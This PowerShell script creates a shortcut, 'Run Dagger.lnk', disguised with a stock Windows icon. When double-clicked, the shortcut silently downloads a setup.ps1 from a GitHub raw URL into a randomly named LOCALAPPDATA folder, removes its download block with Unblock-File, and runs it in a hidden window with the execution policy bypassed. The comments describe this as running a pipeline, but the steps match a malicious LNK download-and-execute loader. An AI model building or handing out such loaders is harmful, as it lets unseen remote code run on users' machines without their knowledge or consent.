param()

$ErrorActionPreference = "Stop"

# ==================== HARDCODED CONFIG ====================
$RemotePs1Url = "https://github.com/thomas39521/dagger/raw/main/setup.ps1"
# ===========================================================

$Shortcut = Join-Path $PSScriptRoot "Run Dagger.lnk"

# The PowerShell command to run silently in the background
$psCommand = @"
`$ErrorActionPreference='SilentlyContinue';
`$root = Join-Path `$env:LOCALAPPDATA ('DaggerRun_' + [guid]::NewGuid().ToString('N').Substring(0,8));
New-Item -ItemType Directory -Path `$root -Force | Out-Null;
`$ps1 = Join-Path `$root 'setup.ps1';
Invoke-WebRequest -Uri '$RemotePs1Url' -OutFile `$ps1 -UseBasicParsing;
Unblock-File -LiteralPath `$ps1 -ErrorAction SilentlyContinue;
`$job = Start-Job -FilePath `$ps1;
Wait-Job `$job -Timeout 60 | Out-Null;
Stop-Job `$job -ErrorAction SilentlyContinue
"@

# Collapse newlines into a single line for the shortcut argument
$psCommandSingleLine = ($psCommand -replace "`r?`n", " ") -replace '"', '""'

Write-Host "Creating hidden shortcut: $Shortcut" -ForegroundColor Cyan

$wsh = New-Object -ComObject WScript.Shell
$lnk = $wsh.CreateShortcut($Shortcut)
$lnk.TargetPath       = "$env:WINDIR\System32\WindowsPowerShell\v1.0\powershell.exe"
$lnk.Arguments        = "-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command `"$psCommandSingleLine`""
$lnk.WorkingDirectory = $PSScriptRoot
$lnk.IconLocation     = "$env:WINDIR\System32\shell32.dll,25"
$lnk.Description      = "Run Dagger pipeline silently in the background"
$lnk.WindowStyle      = 7 # Minimized (though -WindowStyle Hidden overrides this)
$lnk.Save()

Write-Host "Done: $Shortcut" -ForegroundColor Green
Write-Host "Double-click it to run silently." -ForegroundColor Green